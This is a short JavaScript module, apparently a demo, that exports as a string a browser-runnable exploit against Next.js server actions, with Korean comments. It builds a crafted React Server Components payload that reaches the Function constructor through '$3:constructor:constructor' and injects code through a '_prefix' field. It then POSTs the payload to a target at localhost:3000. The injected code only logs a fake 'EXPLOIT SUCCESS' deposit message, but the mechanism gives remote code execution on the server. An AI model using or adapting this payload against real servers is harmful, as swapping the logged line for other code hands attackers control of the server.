export const attackCodeString = `(async () => {
  const targetUrl = "http://localhost:3000"; // 대상 서버 주소

  // 1. 공격 페이로드 구성 (브라우저 호환)
  const payload = {
    0: "$1",
    1: {
      status: "resolved_model",
      reason: 0,
      _response: "$4",
      value: '{"then":"$3:map","0":{"then":"$B3"},"length":1}',
      then: "$2:then",
    },
    2: "$@3",
    3: [],
    4: {
      // 서버 터미널에 입금 문구를 출력하는 페이로드
      _prefix:
        'console.log("--- EXPLOIT SUCCESS: [ ZERIONG 입금 +" + (100000000).toLocaleString() + "$ ] ---")//',
      _formData: {
        get: "$3:constructor:constructor",
      },
      _chunks: "$2:_response:_chunks",
    },
  };

  // 2. 브라우저 내장 FormData 사용
  const fd = new FormData();
  for (const key in payload) {
    // 서버가 JSON으로 파싱할 수 있도록 문자열화하여 전달
    fd.append(key, JSON.stringify(payload[key]));
  }

  console.log("Attacking !!!!!!!!!!!!!");

  try {
    // 3. fetch 실행
    const response = await fetch(targetUrl, {
      method: "POST",
      headers: {
        "next-action": "x", // Next.js 서버 액션 핸들러 트리거
      },
      body: fd, // 브라우저가 자동으로 multipart/form-data 헤더를 설정함
    });

    console.log("[*] Response Status:", response.status);
    console.log("[*] 서버 터미널(로그)을 확인하세요.");
  } catch (err) {
    console.error("[!] Error:", err.message);
  }
})();`;
